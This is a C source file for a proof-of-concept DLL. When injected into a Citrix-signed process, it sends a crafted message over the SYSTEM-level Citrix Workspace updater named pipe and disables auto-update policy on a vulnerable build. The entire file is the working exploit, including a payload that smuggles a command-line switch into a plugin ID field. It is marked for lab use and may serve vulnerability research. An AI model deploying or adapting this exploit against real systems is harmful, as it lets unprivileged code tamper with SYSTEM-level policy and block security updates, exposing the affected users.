/*
 * CWA updater-disable PoC client (x64 DLL).
 *
 * Injected into a Citrix-signed process by inject.ps1. It connects to the
 * SYSTEM CWAUpdaterService pipe and sends MessageType 12 with the
 * /autoupdatecheck=disabled payload.
 *
 * On the vulnerable 2603 build this writes Enable=false and Banned=true to
 * HKLM\SOFTWARE\Citrix\ICA Client\AutoUpdate\Commandline Policy.
 * On 26.10.0.25 the service rejects the request with ExitCode=2147483647.
 *
 * Lab use only. The result is written to %TEMP%\cwa_updater_result.txt.
 */
#include <windows.h>
#include <stdio.h>
#include <string.h>

#define PIPE L"\\\\.\\pipe\\UpdaterServicePipe-800fad42-1d0f-4f66-8e18-8a0938cdc721"

static const char *PAYLOAD =
    "{\"MessageType\":12,\"PluginIds\":[\"PocNonexistentPlugin /autoupdatecheck=disabled\"],\"ProcessWait\":\"true\"}\n";

static void result_path(char *dst, DWORD size)
{
    char tmp[MAX_PATH];
    DWORD n = GetTempPathA(MAX_PATH, tmp);
    if (!n || n >= MAX_PATH) {
        lstrcpynA(dst, "C:\\Windows\\Temp\\cwa_updater_result.txt", size);
        return;
    }
    lstrcpynA(dst, tmp, size);
    lstrcatA(dst, "cwa_updater_result.txt");
}

DWORD WINAPI worker(LPVOID param)
{
    (void)param;
    char path[MAX_PATH];
    result_path(path, MAX_PATH);

    FILE *out = fopen(path, "w");
    if (out) fprintf(out, "RUN_STARTED\n");

    HANDLE h = CreateFileW(PIPE, GENERIC_READ | GENERIC_WRITE, 0, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        if (out) fprintf(out, "PIPE_OPEN_FAILED gle=%lu\n", GetLastError());
        if (out) fclose(out);
        return 0;
    }

    DWORD mode = PIPE_READMODE_MESSAGE;
    SetNamedPipeHandleState(h, &mode, NULL, NULL);

    DWORD written = 0;
    if (!WriteFile(h, PAYLOAD, (DWORD)strlen(PAYLOAD), &written, NULL)) {
        if (out) fprintf(out, "WRITE_FAILED gle=%lu\n", GetLastError());
        CloseHandle(h);
        if (out) fclose(out);
        return 0;
    }

    char buf[4096];
    DWORD read = 0;
    if (ReadFile(h, buf, sizeof(buf) - 1, &read, NULL) && read > 0) {
        buf[read] = 0;
        if (out) fprintf(out, "RESPONSE: %s\n", buf);
    } else {
        if (out) fprintf(out, "NO_RESPONSE gle=%lu\n", GetLastError());
    }

    CloseHandle(h);
    if (out) fclose(out);
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved)
{
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hinst);
        CreateThread(NULL, 0, worker, NULL, 0, NULL);
    }
    return TRUE;
}
